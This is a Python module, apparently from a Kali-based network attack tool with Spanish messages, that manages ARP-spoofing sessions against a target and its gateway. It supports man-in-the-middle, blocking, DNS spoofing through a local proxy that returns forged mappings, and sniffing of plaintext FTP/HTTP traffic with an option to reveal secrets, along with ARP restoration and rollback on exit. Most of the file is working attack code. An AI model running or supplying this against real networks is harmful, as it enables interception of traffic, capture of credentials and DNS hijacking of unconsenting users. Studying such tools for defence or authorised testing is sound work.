"""Active IPv4 session lifecycle and local DNS proxy."""
from dataclasses import asdict
from ipaddress import IPv4Address
import json
import os
import queue
import re
import socket
import threading
import time
from pathlib import Path
from .core import Interface, ToolError, check_raw_socket, utc_now
from .packets import scapy_api, arp_frames, dns_response, dns_failure, inspect_plaintext
from .system import NetworkChanges


def validate_peers(interface, target, gateway):
    try:
        target, gateway = IPv4Address(target), IPv4Address(gateway)
    except ValueError as exc:
        raise ToolError('Objetivo y gateway deben ser direcciones IPv4.') from exc
    for ip in (target, gateway):
        if ip not in interface.network or ip in (interface.network.network_address, interface.network.broadcast_address):
            raise ToolError('Objetivo y gateway deben ser hosts de la red seleccionada.')
        if ip.is_multicast or ip.is_unspecified or ip.is_loopback:
            raise ToolError('Se requiere una dirección unicast del segmento local.')
    if len({str(target), str(gateway), interface.ip}) != 3:
        raise ToolError('Kali, objetivo y gateway deben ser equipos distintos.')
    return str(target), str(gateway)


class DNSProxy:
    def __init__(self, address, target, resolver, mappings, emit):
        self.target, self.resolver, self.mappings, self.emit = target, resolver, mappings, emit
        self.socket = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self.socket.settimeout(0.2)
        try:
            self.socket.bind((address, 0))
        except BaseException:
            self.socket.close()
            raise
        self.port = self.socket.getsockname()[1]
        self.stop_event = threading.Event()
        self.thread = None
        self.error = None

    def start(self):
        self.thread = threading.Thread(target=self.run, name='dns-proxy', daemon=False)
        self.thread.start()

    def run(self):
        try:
            while not self.stop_event.is_set():
                try:
                    data, peer = self.socket.recvfrom(4096)
                except socket.timeout:
                    continue
                if peer[0] != self.target:
                    continue
                response, detail = dns_response(data, self.mappings)
                if response is None:
                    try:
                        # A connected socket accepts answers only from the chosen resolver.
                        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as upstream:
                            upstream.settimeout(1.5)
                            upstream.connect((self.resolver, 53))
                            upstream.send(data)
                            response = upstream.recv(4096)
                        if len(response) < 12 or response[:2] != data[:2] or not response[2] & 0x80:
                            raise ValueError('Respuesta DNS inválida del resolver')
                        self.emit('dns_forwarded', resolver=self.resolver)
                    except (OSError, ValueError) as exc:
                        response = dns_failure(data)
                        self.emit('dns_error', message=str(exc))
                if response and not self.stop_event.is_set():
                    self.socket.sendto(response, peer)
                    if detail:
                        self.emit('dns_answer_sent', **detail)
        except Exception as exc:
            if not self.stop_event.is_set():
                self.error = str(exc)
                self.emit('dns_error', message=self.error)

    def close(self):
        self.stop_event.set()
        if self.thread and self.thread.ident:
            self.thread.join(3)
        self.socket.close()
        if self.thread and self.thread.is_alive():
            self.thread.join()


def resolve_mac(interface, ip):
    s = scapy_api()
    request = s['Ether'](src=interface.mac, dst='ff:ff:ff:ff:ff:ff') / s['ARP'](
        op=1, psrc=interface.ip, hwsrc=interface.mac, pdst=ip)
    answers, _ = s['srp'](request, iface=interface.name, timeout=2, retry=1, verbose=False)
    macs = {str(reply[s['ARP']].hwsrc).lower() for _, reply in answers
            if reply.haslayer(s['ARP']) and reply[s['ARP']].op == 2 and str(reply[s['ARP']].psrc) == ip}
    if len(macs) != 1:
        raise ToolError(f'{ip}: se esperaba una MAC única; se recibieron {len(macs)}.')
    mac = macs.pop()
    if not re.fullmatch(r'(?:[0-9a-f]{2}:){5}[0-9a-f]{2}', mac) or int(mac[:2], 16) & 1:
        raise ToolError('Respuesta ARP con MAC no unicast.')
    return mac


class ActiveSession:
    def __init__(self, interface, target, gateway, mode='mitm', mappings=None,
                 resolver=None, show_secrets=False, duration=0, log_path=None):
        if mode not in ('mitm', 'dns', 'block', 'inspect'):
            raise ToolError('Modo de sesión no válido.')
        self.interface = interface
        self.target, self.gateway = validate_peers(interface, target, gateway)
        self.mode, self.mappings = mode, mappings or {}
        self.resolver = str(IPv4Address(resolver or gateway))
        if self.resolver in (self.target, interface.ip):
            raise ToolError('El resolver debe ser otro equipo, normalmente el router.')
        if mode == 'dns' and not self.mappings:
            raise ToolError('Configura al menos un dominio=IPv4 para DNS.')
        if duration < 0:
            raise ToolError('La duración no puede ser negativa.')
        self.duration, self.show_secrets = duration, show_secrets
        self.log_path = log_path
        self.stop_event = threading.Event()
        self.events = queue.Queue(maxsize=512)
        self.stats_lock = threading.Lock()
        self.stats = {'packets_observed': 0, 'arp_pairs_sent': 0, 'dns_answers_sent': 0, 'dns_forwarded': 0,
                      'plaintext_events': 0, 'events_dropped': 0}
        self.state, self.error = 'ready', None
        self.cleanup_errors = []
        self.changes = NetworkChanges()
        self.sender = self.listener = self.sniffer = self.proxy = None
        self.target_mac = self.gateway_mac = None
        self.log = None
        self.log_count = 0
        self.log_lock = threading.Lock()
        self.started_at = self.finished_at = None
        self.acquired = False

    def emit(self, kind, **detail):
        event = {'time': utc_now(), 'event': kind, **detail}
        if kind == 'dns_forwarded':
            with self.stats_lock:
                self.stats['dns_forwarded'] += 1
        try:
            if kind != 'dns_forwarded':
                self.events.put_nowait(event)
        except queue.Full:
            with self.stats_lock:
                self.stats['events_dropped'] += 1
        if self.log:
            with self.log_lock:
                if self.log_count < 10000:
                    try:
                        self.log.write(json.dumps(event, ensure_ascii=True) + '\n')
                        self.log.flush()
                        self.log_count += 1
                    except OSError as exc:
                        self.error = f'No se puede escribir el registro: {exc}'
                        self.stop_event.set()
                elif self.log_count == 10000:
                    self.log_count += 1
                    self.stop_event.set()
                    self.error = 'Límite de 10000 eventos de registro alcanzado.'
        if kind == 'dns_answer_sent':
            with self.stats_lock:
                self.stats['dns_answers_sent'] += 1

    def observe(self, packet):
        try:
            s = scapy_api()
            if not packet.haslayer(s['IP']) or not packet.haslayer(s['Ether']):
                return
            ip, eth = packet[s['IP']], packet[s['Ether']]
            if self.target not in (ip.src, ip.dst) or eth.dst.lower() != self.interface.mac.lower():
                return
            with self.stats_lock:
                self.stats['packets_observed'] += 1
            if self.mode == 'inspect' and ip.src == self.target and packet.haslayer(s['TCP']) and packet.haslayer(s['Raw']):
                tcp = packet[s['TCP']]
                if tcp.dport not in (21, 80):
                    return
                for detail in inspect_plaintext(bytes(packet[s['Raw']].load), tcp.dport, self.show_secrets):
                    with self.stats_lock:
                        self.stats['plaintext_events'] += 1
                    self.emit('plaintext', source=ip.src, destination=ip.dst, **detail)
        except Exception as exc:
            self.emit('capture_error', message=str(exc))

    def setup(self):
        check_raw_socket(self.interface)
        self.changes.acquire()
        self.acquired = True
        s = scapy_api()
        self.target_mac = resolve_mac(self.interface, self.target)
        self.gateway_mac = resolve_mac(self.interface, self.gateway)
        if len({self.interface.mac.lower(), self.target_mac, self.gateway_mac}) != 3:
            raise ToolError('Kali, objetivo y gateway deben tener MAC diferentes; revisa proxy ARP o la red virtual.')
        self.sender = s['conf'].L2socket(iface=self.interface.name)
        # Capture startup must succeed before altering forwarding, firewall or peers.
        self.listener = s['conf'].L2listen(iface=self.interface.name,
                                          filter=f'ip and host {self.target}')
        ready = threading.Event()
        self.sniffer = s['AsyncSniffer'](opened_socket=self.listener, prn=self.observe,
                                        store=False, started_callback=ready.set)
        self.sniffer.start()
        if not ready.wait(3):
            raise ToolError('No arrancó la captura. Comprueba libpcap y los permisos de red.')
        if self.mode == 'dns':
            self.proxy = DNSProxy(self.interface.ip, self.target, self.resolver, self.mappings, self.emit)
            self.proxy.start()
            self.changes.prepare_dns_tracking(self.interface.ip, self.target, self.proxy.port)
        self.changes.configure(self.interface.name, self.target, self.mode,
                               self.proxy.port if self.proxy else None)
        # Persist enough information to resend restoration packets after a forced exit.
        self.changes.data['peers'] = {'interface': asdict(self.interface), 'target': self.target,
                'target_mac': self.target_mac, 'gateway': self.gateway, 'gateway_mac': self.gateway_mac}
        self.changes.save()
        self.emit('prepared', target=self.target, target_mac=self.target_mac,
                  gateway=self.gateway, gateway_mac=self.gateway_mac, mode=self.mode)

    def run(self):
        if self.state != 'ready':
            raise ToolError('La sesión no puede reiniciarse.')
        self.state, self.started_at = 'starting', utc_now()
        try:
            if self.log_path:
                fd = os.open(Path(self.log_path).expanduser(), os.O_CREAT | os.O_EXCL | os.O_WRONLY, 0o600)
                self.log = os.fdopen(fd, 'w', encoding='utf-8')
            self.setup()
            self.state = 'running'
            deadline = time.monotonic() + self.duration if self.duration else None
            frames = arp_frames(self.interface, self.target, self.target_mac, self.gateway, self.gateway_mac)
            while not self.stop_event.is_set():
                if deadline and time.monotonic() >= deadline:
                    break
                if self.proxy and self.proxy.error:
                    raise ToolError('Proxy DNS: ' + self.proxy.error)
                if self.sniffer and (not self.sniffer.running or getattr(self.sniffer, 'exception', None)):
                    raise ToolError('La captura terminó de forma inesperada.')
                for frame in frames:
                    self.sender.send(frame)
                with self.stats_lock:
                    self.stats['arp_pairs_sent'] += 1
                self.stop_event.wait(min(2, max(0, deadline - time.monotonic())) if deadline else 2)
        except Exception as exc:
            self.error = str(exc)
            self.emit('error', message=self.error)
        finally:
            self.state = 'stopping'
            try:
                self.cleanup()
            except Exception as exc:
                self.cleanup_errors.append(f'Limpieza: {exc}')
            finally:
                self.changes.release()
            self.finished_at = utc_now()
            self.state = 'cleanup_failed' if self.cleanup_errors else ('failed' if self.error else 'stopped')
            self.emit('finished', state=self.state, cleanup_errors=self.cleanup_errors)
            if self.log:
                self.log.close()
                self.log = None

    def cleanup(self):
        self.stop_event.set()
        # No poison worker exists: run() has left its send loop before cleanup begins.
        if self.sniffer:
            try:
                if self.sniffer.running:
                    self.sniffer.stop()
                elif self.sniffer.thread:
                    self.sniffer.join()
            except Exception as exc:
                self.cleanup_errors.append(f'Captura: {exc}')
        if self.listener:
            try:
                self.listener.close()
            except Exception as exc:
                self.cleanup_errors.append(f'Socket de captura: {exc}')
        if self.acquired:
            peers = self.changes.data['peers']
            if peers and self.sender:
                try:
                    for _ in range(5):
                        for frame in arp_frames(self.interface, self.target, self.target_mac,
                                                self.gateway, self.gateway_mac, restore=True):
                            self.sender.send(frame)
                        time.sleep(0.15)
                    self.changes.data['peers'] = None
                    self.changes.save()
                    self.emit('arp_restoration_sent', message='Paquetes correctivos enviados; verificar tablas ARP en ambos equipos.')
                except Exception as exc:
                    self.cleanup_errors.append(f'ARP: {exc}')
            try:
                self.cleanup_errors.extend(self.changes.rollback())
            except Exception as exc:
                self.cleanup_errors.append(f'Restauración local: {exc}')
        if self.proxy:
            try:
                self.proxy.close()
            except Exception as exc:
                self.cleanup_errors.append(f'Proxy DNS: {exc}')
        if self.sender:
            try:
                self.sender.close()
            except Exception as exc:
                self.cleanup_errors.append(f'Socket de envío: {exc}')
        if self.acquired:
            try:
                self.changes.finish()
            finally:
                self.changes.release()

    def snapshot(self):
        with self.stats_lock:
            stats = dict(self.stats)
        return {'version': '0.3.0', 'mode': self.mode, 'state': self.state,
                'interface': asdict(self.interface), 'target': self.target, 'gateway': self.gateway,
                'target_mac': self.target_mac, 'gateway_mac': self.gateway_mac,
                'mappings': self.mappings, 'resolver': self.resolver if self.mode == 'dns' else None,
                'started_at': self.started_at, 'finished_at': self.finished_at,
                'stats': stats, 'error': self.error, 'cleanup_errors': list(self.cleanup_errors)}


def recover(details=False):
    changes = NetworkChanges()
    errors = []
    changes.acquire(recovery=True)
    try:
        if not changes.path.exists():
            return {'found': False, 'errors': []} if details else []
        changes.load()
        peers = changes.data['peers']
        if peers:
            try:
                interface = Interface(**peers['interface'])
                validate_peers(interface, peers['target'], peers['gateway'])
                s = scapy_api()
                with s['conf'].L2socket(iface=interface.name) as sender:
                    for _ in range(5):
                        for frame in arp_frames(interface, peers['target'], peers['target_mac'],
                                                peers['gateway'], peers['gateway_mac'], restore=True):
                            sender.send(frame)
                        time.sleep(0.15)
                changes.data['peers'] = None
                changes.save()
            except Exception as exc:
                errors.append(f'ARP: {exc}')
        errors.extend(changes.rollback())
        changes.finish()
    finally:
        changes.release()
    return {'found': True, 'errors': errors} if details else errors
